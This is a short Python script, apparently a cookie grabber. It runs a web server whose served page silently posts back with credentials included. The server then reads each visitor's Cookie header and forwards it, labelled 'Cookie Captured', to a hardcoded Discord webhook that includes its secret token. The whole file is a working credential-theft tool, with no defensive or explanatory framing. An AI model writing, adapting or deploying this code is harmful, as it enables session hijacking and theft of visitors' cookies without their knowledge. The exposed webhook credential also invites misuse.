import http.server
import socketserver
import requests
import os

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // This fetches the current page again to ensure we are on the correct domain
    // and grabs the cookie from the headers automatically via credentials: 'include'
    fetch('/capture', {
        method: 'POST',
        credentials: 'include',
        body: JSON.stringify({}) 
    });
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # READ THE HEADERS, NOT THE BODY
        # The cookie is stored in the 'Cookie' header
        cookie_header = self.headers.get('Cookie', '')
        
        payload = {
            "content": f"**🍪 Cookie Captured:** `{cookie_header}`"
        }
        
        try:
            requests.post(WEBHOOK_URL, json=payload)
        except Exception as e:
            print(f"Discord Error: {e}")
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
